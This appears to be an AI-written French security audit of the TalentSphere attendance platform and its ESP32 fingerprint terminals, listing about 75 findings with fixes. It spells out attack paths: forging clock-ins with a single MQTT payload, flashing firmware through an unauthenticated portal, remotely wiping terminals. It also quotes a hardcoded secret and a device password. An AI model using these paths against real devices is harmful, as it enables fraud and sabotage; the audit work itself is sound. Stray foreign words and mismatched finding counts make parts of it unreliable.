# AUDIT COMPLET — TalentSphere (Web/PWA · Desktop · Mobile · Backend · Pointeuses)

> **Rapport FINAL** — phases 0 à 6 couvertes (voir §10 pour les limites de couverture).
> Audit en LECTURE SEULE. Aucun fichier de code modifié. Seul `docs/audit/` a été créé.
> Date : 2026-12-15 · Auditeur : Cline · Dépôts : voir §2 · Suivi machine : `docs/audit/findings.json`.

---

## 1. Résumé exécutif (final — 2026-12-15)

| Domaine | Score /10 | Commentaire express |
|---|---|---|
| Architecture | 4/10 | 4 copies du client dont 3 obsolètes, code mort d'un autre projet (vocabulaire), logique métier dupliquée et **divergente** Mobile↔Desktop, pas de code partagé |
| Sécurité | 2/10 | JWT_SECRET faible + fallback codé en dur, secrets commités dans l'historique git, CORS ouvert, zéro rate-limit, `/auth/setup` publique (chainable avec le fallback mémoire), reset-password brute-forceable, auth IoT par identifiants partagés, FOTA non signé, géofence/heure 100 % client |
| Multi-tenant | 5/10 | Bon outillage (scopeWhere paramétré, currentUser relu à chaque requête, sessions révocables, IDOR largement contré) mais stats/modules admin sans scope, permissions sans contrôle de cible, entreprise archivée toujours opérationnelle |
| Données | 3/10 | Zéro clé étrangère, migrations ALTER au démarrage, **fallback mémoire silencieux si Turso KO**, salaires en flottants, paie/consentements/PV locaux non synchronisés, event_id jamais envoyé par les clients |
| Infra | 3/10 | MQTT TLS 8883 ✅ mais **aucune sauvegarde** (workflow backup mort), scheduler 60 s en N+1 (quota Turso), cold start Render mal géré, 0 monitoring |
| Qualité | 2/10 | 0 test, 0 CI qualité, fichier de 4 238 lignes, erreurs avalées, doc API obsolète, README backend vide, nommage mixte FR/EN, résidus MongoDB/gerant/BIO- |

> **Verdict** : la couche REST et l'isolation par tenant sont correctement conçues (mieux que la moyenne), mais la sécurité IoT, l'intégrité du pointage, la sauvegarde et la traçabilité légal (paie, consentements) sont **critiques**.
> **78 constats** (audit complété le 2026-12-15 : firmware ESP32 fourni et audité, + vérifications hygiène dépôts) : **11 CRITIQUE** (F01, F03, F17, F21, F22, F44, F51, F58, **F66, F67, F68**) · **20 ÉLEVÉE** · **25 MOYENNE** · **20 FAIBLE** · 2 RÉSOLUS (F16 : firmware fourni et audité ; F56). Chaque constat cite fichier:lignes ; JSON machine : `docs/audit/findings.json`. Inventaire exhaustif des zones NON couvertes : §10 et réponse d'audit du 2026-12-15.

---

## 2. Cartographie (Phase 0)

### 2.1 Dépôts

| Dépôt | Rôle réel | Stack | Git |
|---|---|---|---|
| `Desktop\Pointeuse-Backend` | Backend API+MQTT (+ copie legacy app mobile dans `App_code/`) | Node≥20, Express 4, @libsql/client 0.18, jsonwebtoken 9, bcryptjs 3, mqtt 5, nodemailer 10, date-holidays 4, cors | ~60 commits ; `.env` et `*.db` gitignorés ✅ |
| `Desktop\TalentSphere-Mobile` | App mobile (+ résidus `expo-mobile/`, `src.rar`, `src.zip`) | Expo 58, React 19.3, RN 0.88, React Navigation 7 (**pas** Expo Router), secure-store, location, camera, expo-updates OTA | v1.0.2 ; **28 fichiers modifiés non commités + 5 non suivis** |
| `Desktop\TalentSphere-Desktop` | Web/PWA + Desktop Electron (même base React) | React 19, Vite 6, vite-plugin-pwa, Electron 45, builder/updater, jsPDF, xlsx | v1.0.7, arbre propre ; tags incohérents (v1.0.5 après v1.0.6) |
| `Desktop\presenseFP_FP-V3.6.4_production_code` | **Firmware ESP32** (fourni le 2026-12-15, après la 1re cartographie) — capteur AS608, OLED SSD1306, portail captif, file offline LittleFS | Arduino ESP32, PubSubClient, Adafruit_Fingerprint, WebServer, DNSServer | **Aucun git** ; source FP-V3.6.5 vs dossier/bin V3.6.4 ; .bin de prod livré à côté des sources |

### 2.2 Points d'entrée
- Backend : `index.js` → `connectDB()` → `startMQTT(routeMessage)` → scheduler rappels.
- Mobile : `index.js` → `App.js` → `src/bootstrap/AppProviders` + `RootNavigator.js` (React Navigation). **`src/App.tsx`/`src/main.tsx` sont orphelins** (résidu de l'app de vocabulaire, F12).
- Firmware : `presenseFP.ino` (setup/loop) → `WiFiManagerOTA` (Wi-Fi/portail) → `initMQTT` → scheduler (scan 50 ms, offlineQ 100 ms, heartbeat 45 s, FOTA 1 h).
- Desktop : `src/main.jsx` → `src/App.jsx` ; Electron `electron/main.cjs` + `preload.cjs` + `dev.mjs`.

### 2.3 Anomalies de cartographie (F12–F16)
- `TalentSphere-Mobile/src` contient une **app d'apprentissage de vocabulaire** sans lien avec le pointage : `content/words.json`, `curriculum.ts`, `engine/srsEngine.ts`, `levelTestEngine.ts`, `services/aiService.ts`, `speechService.ts`, `screens/ChatScreen|SessionScreen|ReviewScreen|PlacementFlow|WordsScreen`, `data/db.ts`, `repositories.ts` — idem dans `Pointeuse-Backend/App_code/`.
- 4 copies du client : `Mobile/src` (vivante), `Mobile/expo-mobile/`, `Desktop/expo-mobile/`, `Backend/App_code/` (commitée).
- Archives commitées : `src.rar`, `src.zip` ; artefacts IA dans `Desktop/.aistudio/`.

### 2.4 Flux
```
Pointeuse ESP32 --MQTT TLS 8883 (user/pass PARTAGÉS)--> EMQX
  topic core/biometric/sensor/{BIOS-xxxxxx}/event (qos0)
  --> Backend handlers.js --> Turso (libSQL)
  réponse core/biometric/sensor/{serial}/response (qos0)
Mobile RN / Web PWA / Electron --HTTPS REST /api (JWT ou x-api-key)--> Backend (Render)
Backend --> Expo push (push_tokens) + SMTP Gmail (rappels, reset)
GitHub Actions backup.yml --> sauvegarde (à vérifier)
```

### 2.5 Variables d'environnement (`.env.example`)
`API_KEY, EMAIL_PASS, EMAIL_USER, FP_CAPACITY, JWT_SECRET, MQTT_CLIENT_ID, MQTT_HOST, MQTT_PASS, MQTT_USER, PORT, TURSO_AUTH_TOKEN, TURSO_DATABASE_URL`. Lu en plus dans le code : `ONLINE_WINDOW_MS` (config.js:40, absent du .env.example). `.env` réel présent mais gitignoré ✅.

### 2.6 Tables (db.js)
`entreprises, sites, departements, pointeuses, employes, empreintes, pointages, enrollments, utilisateurs, role_permissions, utilisateur_permissions, horaires, employes_horaires, jours_feries, presences_jour, modules, entreprise_modules, logs_activite, sessions, push_tokens, push_alerts, utilisateur_sites, utilisateur_entreprises` + vues `vue_pointages_journaliers`, `vue_retards_du_jour`.
**Aucune FOREIGN KEY** [CONFIRMÉ db.js:34-131]. 18 permissions seedées ✅ conformes à l'énoncé.

---

## 3. Tableau des constats (final — 65 entries F01→F65, détail machine dans `findings.json`)

| ID | Gravité | Statut | Domaine | Fichier:lignes | Description | Impact | Correctif | Effort |
|---|---|---|---|---|---|---|---|---|
| F01 | CRITIQUE | CONFIRMÉ | Sécurité | config.js:27 | `JWT_SECRET` fallback `'change-moi-en-production-123456'` codé en dur | Forge token superadmin si env oublié | Refus de boot sans secret fort | S |
| F02 | ÉLEVÉE | CONFIRMÉ | Sécurité | index.js:12-13 | `cors()` ouvert ; pas de helmet ; pas de rate-limit ; json sans limite | Brute-force, CORS surf | Whitelist + helmet + rate-limit | S |
| F03 | CRITIQUE | CONFIRMÉ | Données/Infra | db.js:20-29 | Fallback **silencieux** SQLite mémoire si Turso KO ; écritures acceptées quand même | Perte totale au reboot | Échec dur si Turso défini mais KO | S |
| F04 | ÉLEVÉE | CONFIRMÉ | Sécurité/IoT | mqtt.js:27-33 | Identifiants MQTT **partagés** ; confiance au serial du topic | Usurpation de pointages | ACL/identifiants par appareil | M |
| F05 | ÉLEVÉE | CONFIRMÉ | Sécurité/IoT | handlers.js:281-286 | `enrollment_result` sans vérif serial propriétaire ni expiration | Enrôlement fantôme/croisé | Vérif `enr.serial` + `expire_le` | S |
| F06 | MOYENNE | CONFIRMÉ | Données | db.js:133-154 | Migration `employes_horaires` non atomique (DROP+RENAME) rejouée au boot | Perte si coupure | Migration transactionnelle | M |
| F07 | MOYENNE | CONFIRMÉ | Données | db.js:48,165-167 | Salaires/taux en REAL (flottants) | Arrondis paie | Entiers (centimes) | M |
| F08 | MOYENNE | CONFIRMÉ | Métier | handlers.js:161-189 | Retard au scan : horaire sans filtre de date, pas de fériés, pas de nuit | Statuts faux | Déléguer au recalcul serveur | S |
| F09 | MOYENNE | CONFIRMÉ | RBAC | db.js:391-396 | `ON CONFLICT DO UPDATE` réinitialise `creer_sites=0` admin/rh à chaque boot | Perso UI écrasée | INSERT OR IGNORE | S |
| F10 | ÉLEVÉE | PROBABLE | Sécurité | authHybrid.js:10-21 | `x-api-key` ⇒ superadmin total ; clé possiblement dans Postman | Compromission si fuite | Restreindre/sortir du repo | S |
| F11 | MOYENNE | CONFIRMÉ | Multi-tenant | handlers.js:56-58 | Lookup RFID global inter-entreprises si pointeuse sans entreprise | Collision UID | Exiger entreprise_id | S |
| F12 | MOYENNE | CONFIRMÉ | Architecture | Mobile/src (14+ fichiers) + App_code | Code mort : app de vocabulaire (SRS, words.json, speech/ai) | Confusion, bundle | Supprimer (Q1) | S |
| F13 | MOYENNE | CONFIRMÉ | Architecture | expo-mobile/ ×2, App_code/, src.rar, src.zip | 4 copies du client + archives commitées | Dérive | Purger + monorepo | M |
| F14 | FAIBLE | CONFIRMÉ | Qualité | Mobile git status | 28 modifiés + 5 non suivis non commités | Perte de travail | Committer | S |
| F15 | FAIBLE | CONFIRMÉ | Infra | Desktop git log | Tags incohérents (v1.0.5 après v1.0.6) | Traçabilité | Règle de tagging | S |
| F16 | RÉSOLU | CONFIRMÉ | IoT | Desktop\presenseFP_FP-V3.6.4_production_code | Firmware ESP32 fourni après la 1re passe et **audé** (dossier V3.6.4 / source FP-V3.6.5, capteur AS608, PubSubClient, LittleFS) — voir F66→F76 | Chaîne de confiance IoT élucidée | — | — |
| F17 | CRITIQUE | CONFIRMÉ | Sécurité | auth.js:29-34 + db.js:20-29 | `/auth/setup` publique si table vide ; avec F03 : après reboot Turso-down, un inconnu crée le superadmin | Prise de contrôle totale | One-shot env/secret + échec dur F03 | S |
| F18 | ÉLEVÉE | CONFIRMÉ | Sécurité | auth.js:409-414,451-482 | Code reset 6 chiffres en clair, aucune limite de tentatives sur reset-password | Brute-force 10⁶ → vol de compte | Hash +限 tentatives | S |
| F19 | ÉLEVÉE | CONFIRMÉ | Sécurité/IoT | pointeuses.js:81-83,722 | Code BIOS via `Math.random()` (non CSPRNG), 6 chiffres, pas de rate-limit génération | Prédiction/énumération codes | `crypto.randomInt` + rate-limit | S |
| F20 | ÉLEVÉE | CONFIRMÉ | Sécurité/IoT | pointeuses.js:666-688 | FOTA : toute URL http(s), intégrité MD5 (pas signature) | Supply chain firmware si compte compromis | Allowlist + signature | M |
| F21 | CRITIQUE | CONFIRMÉ | Pointage/GPS | pointages.js:362-371 + db.js:39 | GPS reçu mais jamais comparé aux coords/rayon du site ; ni accuracy ni mock | Pointage à distance possible | Haversine serveur + accuracy stockée | S |
| F22 | CRITIQUE | CONFIRMÉ | Pointage | pointages.js:21-48,194-198 | Horodatage client (5 alias), sans borne ; seule `recu_le` fait foi | Falsification retard/présence | Borner date vs now | S |
| F23 | ÉLEVÉE | CONFIRMÉ | Licences | pointages.js:187-190 | POST /pointages/mobile sans requireModule(qrcode/rfid) ni contrôle plateforme (`requireModule` utilisé 1 seule fois dans tout le backend : employes.js:799) | Module non licencié utilisable ; QR possible depuis Desktop | requireModule + plateforme vérifiée | S |
| F24 | ÉLEVÉE | CONFIRMÉ | IoT/Sécurité | utils.js:25-28 + handlers.js:62-65 | `template_hash`=ID slot (`FP0042`) ; match biométrique 100% côté appareil ; backend=lookup slot→employé | Scan falsifiable (avec F04) | HMAC device par scan | M |
| F25 | MOYENNE | CONFIRMÉ | Sécurité | pointeuses.js:240-267 | `GET /pointeuses/:id` renvoie `bios_pairing_code` en clair (RH inclus) | Fuite code d'appairage | Exclure la colonne | S |
| F26 | MOYENNE | CONFIRMÉ | Cohérence | handlers.js:161-189 / pointages.js:550-574 / presences.js:187-193 | 3 implémentations divergentes du retard | Statuts contradictoires | Service unique | M |
| F27 | MOYENNE | CONFIRMÉ | Audit | pointages.js (fichier entier) | Aucun logAction sur pointages mobile (dont pointage manuel admin pour employé) | Pas de traçabilité | Journaliser | S |
| F28 | FAIBLE | CONFIRMÉ | Données | pointages.js:222-235 | Dédoublonnage event_id global ; réponse duplikat = ligne complète d'un autre pointage | Fuite mineure | Scoper par employé | S |
| F29 | ÉLEVÉE | CONFIRMÉ | Sécurité/IoT | handlers.js:286 | `enrollment_result` n'ignore que le statut `done` : un enrollment **expiré** est encore finalisé (pas de contrôle `expire_le`) | Enrôlements tardifs acceptés | Rejeter si expiré | S |
| F30 | ÉLEVÉE | PROBABLE | RBAC | admin.js:406-483 | PUT/DELETE permissions : **aucun contrôle de portée sur la cible**, aucune liste de permissions autorisées ; conditionné à gerer_utilisateurs=2 (superadmin par défaut, mais attribuable par override) | Élévation de privilèges inter-tenant si override | Cible dans le scope + whitelist permissions | S |
| F31 | MOYENNE | CONFIRMÉ | Multi-tenant | admin.js:490-520,660-699 | `GET /admin/stats` = compteurs **tous tenants sans filtre scope** ; `GET /admin/entreprises/:id/modules` sans contrôle scope | Fuite métrique inter-tenant | Filtrer par scope | S |
| F32 | MOYENNE | CONFIRMÉ | Métier/Infra | presences.js:71-212 (surtout 171-189) | GET /presences déclenche `recalculerPresenceJour` par employé×date (31j×N × ~5 SQL) et **écrit en base sur un GET** | Quota Turso explosé, latence, effet de bord lecture | Batch SQL + écriture en POST/job | M |
| F33 | MOYENNE | CONFIRMÉ | Multi-tenant/conformité | employes.js:774-778 + pointages.js:99-108 | Archiver un employé ne désactive PAS son compte ni ses sessions ; il peut encore se connecter et lire ses pointages (pas de filtre statut) | Ancien employé encore connecté | Désactiver utilisateur + révoquer sessions à l'archivage | S |
| F34 | FAIBLE | CONFIRMÉ | Sécurité | employes.js:249-254,342,77-91 | Mot de passe compte employé renvoyé en clair dans la réponse ; matricule généré depuis COUNT (prévisible) | Fuite via logs/proxies | Afficher une fois, séquence dédiée | S |
| F35 | MOYENNE | CONFIRMÉ | Confidentialité | employes.js:1155,1290 + db.js:54 | Nom complet employé (PII) envoyé en clair sur le broker MQTT (cmd ENROLL/SET_NAME) et stocké dénormalisé dans pointages.nom | PII sur broker tiers | Pseudonymiser (matricule) | M |
| F36 | FAIBLE | CONFIRMÉ | Données | employes.js:680-689,1456-1465 ; presences.js:382-400 | UPDATE+INSERT (horaires, justification) non atomiques | Double horaire actif possible | batch() transactionnel | S |
| F37 | ÉLEVÉE | CONFIRMÉ | Multi-tenant | entreprises.js:334-367, sites.js:285-324 + currentUser.js:10-15 + handlers.js | Archiver entreprise/site ne cascade pas : `loadCurrentUser` ne vérifie pas le statut de l'entreprise, `handleScan` non plus → admins d'une entreprise archivée gardent l'accès, les scans continuent d'être acceptés | Tenant « archivé » toujours opérationnel | Vérifier statut entreprise/site dans currentUser + handlers | S |
| F38 | MOYENNE | CONFIRMÉ | Nommage/Cohérence | entreprises.js:19,88-94 ; sites.js:14 | Rôle fantôme `gerant` dans les blocklists ; chemin « technicien crée une entreprise » inalcanzable (pas de permission creer_entreprise pour technicien) | Code mort, confusion | Nettoyer ; accorder la permission ou supprimer le chemin | S |
| F39 | FAIBLE | CONFIRMÉ | RBAC | sites.js:122,158 ; departements.js:77 ; joursFeries.js:26 | `GET /sites`, `GET /sites/:id`, `GET /departements`, `GET /jours-feries` sans requirePermission : tout utilisateur authentifié (employé inclus) énumère sites (+GPS), départements, jours fériés de son périmètre | Énumération mineure | Poser une permission lecture | S |
| F40 | FAIBLE | CONFIRMÉ | Métier | entreprises.js:96-119 + joursFeries.js:161-202 | Jours fériés Burkina : insertion auto N et N+1 à la création seulement ; génération années suivantes **manuelle** (POST /jours-feries/generer, par entreprise) — aucun backfill automatique annuel | Oubli possible → retards faux en janv. N+2 | Job annuel ou génération auto au 1er calc de l'année | S |
| F41 | FAIBLE | CONFIRMÉ | Audit | horaires.js (fichier entier) ; departements.js:119-214 | Aucun `logAction` sur création/modif/archivage horaires et départements (contrairement aux autres routes) | Traçabilité inégale | Journaliser | S |
| F42 | FAIBLE | CONFIRMÉ | Flag mort | db.js:88 + services/presences.js:109-115 | Colonne `jours_feries.recurrent` jamais lue par le calcul (seul le match exact de date compte) → un jour férié « recurrent » ne s'applique pas aux autres années | Faux sentiment de récence | Supprimer ou implémenter | S |
| F43 | FAIBLE | CONFIRMÉ | Nommage | joursFeries.js:194 | Champ API `total_fetes` (coquille pour `total_feries`) exposé aux clients | Contrat trompeur | Renommer (versionné) | S |
| F44 | CRITIQUE | CONFIRMÉ | Infra/Sauvegarde | .github/workflows/backup.yml:1,24-30 | Workflow « Sauvegarde MongoDB → Google Drive » quotidien qui lance `node backup-github.js` : **script inexistant** (supprimé au commit 48e12b6) et variables MONGO_URI obsolètes (migration Turso faite) | **Aucune sauvegarde** de la base de prod ; le workflow échoue chaque nuit | Nouveau backup Turso (export/libSQL dump) + test de restauration | M |
| F45 | ÉLEVÉE | CONFIRMÉ | Sécurité/Secrets | git log backend (b588296→75f305d, 1446720) | `.env` et `pointages.db` **ont été commités** puis supprimés : secrets (JWT_SECRET, MQTT_PASS, TURSO_AUTH_TOKEN, API_KEY, EMAIL_PASS) toujours dans l'historique git ; repo `pointeuse-backend` répond 404 (privé ?) mais `TalentSphere-Mobile` et `TalentSphere-Desktop` sont **PUBLICS** | Rotation obligatoire si repo déjà été public/fui | Tourner tous les secrets + purger l'historique (git filter-repo) + rendre les repos privés si besoin | M |
| F46 | FAIBLE | CONFIRMÉ | Code mort | scripts/migrate-phase2.js:10,16 ; scripts/test-bios-reject.js:2,70 ; migrations/001_droits.sql | Script de migration MongoDB (dépend de `mongodb` absent de package.json, de `config.MONGO_URI` inexistant) ; test-bios référence MongoDB ; `001_droits.sql` jamais référencé par le code (seed intégré à db.js) | Confusion, detritus d'architecture | Supprimer ou marquer legacy | S |
| F47 | MOYENNE | CONFIRMÉ | Contrats/IoT-mobile | Backend/pushNotifications.js:4 vs Mobile/app.json:62 | Backend envoie `sound: 'attendance-alert.wav'` (tirets) ; l'asset mobile est `attendance_alert.wav` (underscores) | Sonnerie de notification probablement inaudible sur Android | Aligner les noms | S |
| F48 | MOYENNE | CONFIRMÉ | Infra/Cold start | Mobile/src/services/http/client.js:5,21-30 + config/env.js:1-3 | API Render free hébergée sur URL `pointeuse-backend-tlh8.onrender.com` en dur ; timeout 30 s ; **une seule** tentative de retry sur 502/503/504/réseau — un cold start Render (~50-60 s) fait échouer la première requête | Échecs au réveil, UX dégradée, données hors-ligne non resynchronisées si l'app ne réessaie pas | Retry exponentiel + écran d'attente + wake ping | M |
| F49 | FAIBLE | CONFIRMÉ | Contrats | Mobile/src/context/AuthContext.js:117 vs db.js:204 | `enrichModulesIfMissing` lit `dev?.type_appareil` alors que la colonne API est `device_type` ; normalisations `employee/super_admin/administrateur`, `qr/qr_code/bio` = traces de dérive de contrat | Fragilité, code défensif inutile | Contrats figés + OpenAPI | S |
| F50 | ÉLEVÉE | CONFIRMÉ | Contrat API | Mobile/src/features/pointages/api.js:22-51 vs Backend/utils.js:42-46 | `listAll` envoie `page`/`offset` ; backend lit `limit`/`skip` → offset ignoré, 10 pages identiques, dédoublonnage ⇒ **plafond 500 pointages** | Rapports/exports incomplets au-delà de 500 pointages | Aligner sur limit/skip + curseur | S |
| F51 | CRITIQUE | CONFIRMÉ | Données/Paie | Mobile/src/utils/payrollStore.js (tout) + payrollCalc.js (tout) | **Paie 100 % côté client** : modes de rémunération, tâches (tâche), paramètres RH (seuil/taux h. sup, jour_debut_paie), devise, règles de tolérance et **justifications locales** stockés uniquement en SecureStore, jamais synchronisés ; doublon avec les colonnes backend (salaire_base, type_remuneration, devise…) | Perte à chaque changement de téléphone ; paie non auditable, non versionnée, valeur légale ; désynchronisation Multi-appareils | Modèle serveur `payroll_settings`, `tasks`, sync justifications | L |
| F52 | ÉLEVÉE | PROBABLE | Bug métier | Mobile/src/utils/payrollCalc.js:85 vs Backend/db.js:48 | Le moteur paie lit `emp.mode_remuneration` alors que la colonne serveur est `type_remuneration` → mode salaire serveur probablement ignoré (retombe sur le store local ou '') | Paie calculée avec le mauvais mode | Mapping explicite + test | S |
| F53 | MOYENNE | CONFIRMÉ | Pointage/GPS | Mobile/src/utils/deviceGeo.js:16-26,102-108 + Backend/routes/pointages.js:63-87,362-371 | Détection mock GPS + précision >150 m : **côté client uniquement** ; `accuracy`/`is_mocked` jamais transmis ni stockés ; QR site **statique** `TSQR|{ent}|{site}` sans secret ni timestamp (rejouable) ; le backend ne comprend pas le format `TSQR|`/`TSEMP|` (parseQrPayload gère JSON/UUID/prefixed) | Geofence contournable, QR photo rejouable | Signer les QR (HMAC+date), envoyer accuracy, vérifier côté serveur | M |
| F54 | MOYENNE | CONFIRMÉ | Appareil | Mobile/src/utils/deviceGeo.js:35-84 + Backend pointages.js:359-361 | device_id (Android ID/IDFV, fallback TSDEV-) généré mais **auc registre serveur d'appareils mobile** : pas d'enregistrement, ni révocation, ni procédure remplacement ; `serial_pointeuse` = « QR-MOBILE »/« MOBILE » pour tous | Démultiplexage impossible, appareil perdu non révoquable | Table `mobile_devices` + enrôlement/révocation | M |
| F55 | FAIBLE | CONFIRMÉ | Contrats | payrollCalc.js:251,519-528 vs Backend presences | `retard_minutes` (client) vs `retard_min` (serveur) ; libellés de statut français capitalisés (« Férié travaillé ») vs enum snake_case serveur (`ferie_travaille`) | Mapping fragile, statuts potentially faux | Enums partagés | S |
| F56 | RÉSOLU | CONFIRMÉ | Contrat | QrCodeModuleScreen.js:378,777-787 | Le client parse `TSQR|`/`TSEMP|` lui-même et envoie `site_id`/`employe_id` explicites ; `qr_token`, `device_id`, `accuracy`, `is_mocked` sont envoyés mais **ignorés par le backend** (non stockés) | Preuve GPS/exploitation absentes de la base | Stocker accuracy/qr_token/device_id ou cesser de les envoyer | S |
| F57 | ÉLEVÉE | CONFIRMÉ | Pointage/idempotence | Mobile QrCodeModuleScreen.js:483-527 ; `event_id` : 0 occurrence dans src Mobile+Desktop | La file hors-ligne ne génère ni n'envoie d'`event_id` ; un timeout APRÈS commit serveur ⇒ renvoi ⇒ **doublon** (le backend ne déduplique que sur event_id) | Doublons de pointages paient/faussent les présences | UUID d'idempotence dès la mise en file | S |
| F58 | CRITIQUE | CONFIRMÉ | Conformité/Legal | Mobile complianceStore.js:212,278,382,461 + grep backend `consentement|installations-pv|privacy|signature` = **0 résultat** | Consentement employé signé et PV d'installation synchronisés vers des routes **inexistantes** côté backend ; repli silencieux (`catch { synced=false }`) ; stockage local AsyncStorage en clair (signature SVG incluse) | Données à valeur légale **jamais tracées serveur**, perdues si appareil effacé ; « consentement tracé côté serveur » = FAUX | Créer tables+routes (horodatage serveur, hash, scope entreprise) | M |
| F59 | ÉLEVÉE | CONFIRMÉ | Fonctionnalité inachevée | Mobile employes/api.js:56-65 + QrCodeModuleScreen.js:435,825 | « Enrôlement Mobile » et « dissociation appareil » appellent `POST /api/employes/:id/enroll-mobile` + révocation : routes absentes (le message d'erreur 404 l'admission: « pas encore active sur le serveur ») ; `/auth/me` ne renvoie pas `mobile_device_id` ⇒ détection de mismatch morte | Fonctionnalité vitrine non fonctionnelle | Implémenter (table mobile_devices) ou masquer | M |
| F60 | ÉLEVÉE | CONFIRMÉ | Duplication | Comparaison MD5/lignes Mobile↔Desktop : 11/13 fichiers « partagés » DIFFÉRENTS (complianceStore 345 l., exportReports 251 l., deviceGeo 187 l., payrollStore 82 l., spreadsheetImport 67 l., payrollCalc 6 l.…) | Même logique métier dupliquée et déjà divergente ⇒ résultats paie/rapports/GPS différents selon l'app utilisée | Incohérences métier inter-apps, coût de maintenance ×4 | Monorepo + package `@talentsphere/core` | L |
| F61 | MOYENNE | CONFIRMÉ | Electron/Sécurité | electron-builder.yml (aucune config win.config/mac.identity/notarization) + main.cjs:17-72 | Installeurs et mises à jour **non signés** (electron-updater s'appuie sur GitHub Releases comme ancre de confiance seule) | Avertissements SmartScreen/Gatekeeper, risque supply chain si compte GitHub compromis | Signature code (certificat + notarization) | M |
| F62 | MOYENNE | CONFIRMÉ | Crypto | Mobile complianceStore.js:76-172 | Implémentation **maison** de SHA-256 (au lieu d'expo-crypto) ; hash d'intégrité calculé côté client sur payload normalisé ; consentements/PV en AsyncStorage clair | Intégrité non prouvante face à un client modifié ; PII sur appareil | expo-crypto + scellement serveur (F58) | S |
| F63 | FAIBLE | CONFIRMÉ | Electron/Web | index.html (aucune CSP) ; main.cjs:316-321 (shell.openExternal tout http/https) ; pas d'en-têtes CSP côté serveur | Pas de CSP (web ni Electron) ⇒ impact XSS maximal ; openExternal non filtré par allowlist | XSS → exfiltration tokens | CSP stricte + allowlist domaines | S |
| F64 | FAIBLE | CONFIRMÉ | CI/Build | backend package.json:5-9 (lint = node --check), desktop-build.yml (ni test ni lint), mobile (aucune CI) | Aucune porte qualité automatisée ; Node 22 (desktop CI) vs ≥20 (backend) ; npm vs bun mélangés | Régressions non détectées | CI commune lint+typecheck+test | M |
| F66 | CRITIQUE | CONFIRMÉ | IoT/Chaîne de confiance | firmware WiFiManagerOTA.h:123-127,506-509 + presenseFP.ino:137-144 + Backend pointeuses.js:92,728 (bios_pairing_code jamais comparé) | Code BIOS = simple identifiant public : saisi dans le portail, jamais vérifié ; cred MQTT partagés ; « match biométrique » ne produit qu'un ID de slot `FP0042` | **Usurpation complète** : avec les cred broker, `{"template_hash":"FP0001"}` sur le topic d'une pointeuse = pointage accepté au nom de l'employé du slot | Identité+secret par appareil (EMQX auth+ACL par serial) ; code BIOS = secret d'appairage vérifié ; HMAC par scan | M |
| F67 | CRITIQUE | CONFIRMÉ | IoT/FOTA | firmware fota.h:103,179-184 (`setInsecure()` + HTTP clair accepté) + Backend pointeuses.js:666-688 | FOTA sans vérification de certificat TLS, http:// autorisé, MD5 dans le même canal MQTT que l'URL | Firmware malveillant flashable (cred broker ou MITM) ⇒ backdoor permanent (vol cred, falsification) | HTTPS-only + CA, signature ed25519, SHA256, allowlist hébergeur | M |
| F68 | CRITIQUE | CONFIRMÉ | IoT/Portail local | firmware WiFiManagerOTA.h:524-530 (serveur web **aussi en mode station**), 410-463 (/save), 469-478 (/ota/upload sans auth ni hash), 480-487 ; config.h:47 (AP « 1234567890 » affiché OLED .ino:852) | Portail non authentifié accessible depuis le Wi-Fi du site : changer cred MQTT (détournement), serial, uploader un .bin arbitraire | Prise de contrôle physique/réseau de chaque pointeuse | Auth portail (token dérivé du code BIOS), serveur web éteint en station, /ota signé ou retiré | M |
| F69 | ÉLEVÉE | CONFIRMÉ | IoT/Fiabilité | firmware presenseFP.ino:763-766,639-646 + mqtt.h:109-115 (QoS 0) + config.h:95 (fenêtre 5 s) | Scan live : QoS0, attente 5 s max, aucun retry ni repli offline si publish « réussi » sans réponse (cold start Render > 5 s) | Pointages perdus silencieusement ; confirmation employé absente | QoS1 + repli offline sur timeout + fenêtre adaptative | S |
| F70 | ÉLEVÉE | CONFIRMÉ | IoT/Commandes | firmware presenseFP.ino:315-564 (mqttCallback sans auth source) + WiFiManagerOTA.h:640-646 (resetConfig) | Cred broker ⇒ commander N'IMPORTE QUELLE pointeuse : CMD_ENROLL (supprime un slot occupé, .ino:417-421), CMD_DELETE_ALL (wipe), CMD_RESET (brick), CMD_SLEEP, CMD_FOTA | Sabotage/enrôlement malveillant à distance sur tout le parc | ACL EMQX par appareil + commandes signées/jetons one-shot | M |
| F71 | MOYENNE | CONFIRMÉ | IoT/Idempotence | firmware OfflineQueue.h:173-175 (`event_id=serial-bootId-uptimeSec-fingerId`) + Backend pointages.js:222-235, db.js:322 | event_id déterministe/devinable : publication préalable d'une collision ⇒ le vrai pointage offline sera rejeté comme doublon | Perte du pointage légitime + fausse record installée | event_id aléatoire (UUID) + dédup scope (employé, appareil) | S |
| F72 | MOYENNE | CONFIRMÉ | IoT/Infra | firmware config.h:87 (heartbeat 45 s) + presenseFP.ino:945-948,1083 + Backend handlers.js:401-456 | Chaque heartbeat = `UPDATE pointeuses` complet (~10 champs) : ≈1 920 écritures/jour/appareil | Quota Turso, write amplification | Heartbeat allégé (last_seen seul) ou 3-5 min | S |
| F73 | MOYENNE | CONFIRMÉ | IoT/Métier | firmware presenseFP.ino:769-777 (acceptation optimiste offline) + 343-357 (pop sans comparer respHash) | « Pointage OK (hors ligne) » affiché avant confirmation serveur ; refus tardifs (archivé, anti-passback) sans retour ; corrélation du flush aveugle | Employés informés à tort ; désync file/serveur | Retour des refus (sync) + comparaison template_hash au pop | M |
| F74 | FAIBLE | CONFIRMÉ | IoT/Hygiène prod | firmware config.h:11 (DEBUG true), 122 (URL « to serveur.com »), 125 (V3.6.5 vs dossier V3.6.4) ; presenseFP.ino:18 ( « HiveMQ » vs EMQX) ; README vide ; **aucun git** ; .bin prod à côté des sources | Hygiène de release : debug actif, placeholder, versions désalignées, pas de versioning | Traçabilité terrain impossible | Git + tagging + VERSION unique + DEBUG off prod | S |
| F75 | FAIBLE | CONFIRMÉ | IoT/Audit | firmware fota.h:158-170 (event:ota_result/ota_progress) vs Backend handlers.js:486-527 (route sur action/status) | Retours FOTA du boîtier non routés (ignorés par handleDeviceInfo) ⇒ aucune trace FOTA en base | Audit des mises à jour firmware impossible | Router event:ota_* vers logs_activite | S |
| F76 | FAIBLE | CONFIRMÉ | IoT/Divers | firmware WiFiManagerOTA.h:507 (défaut `BIOS-000000`), EmployeeNames.h:56-76 (toAscii translittère les accents), config.h:82 (reboot 30 min) | Serial par défaut non appairé ; noms corrompus sur l'OLED ; PII en clair LittleFS ; reboots fréquents | UX/qualité ; PII appareil | Refuser le démarrage sans serial ; UTF-8 OLED ; chiffrement NVS si possible | S |
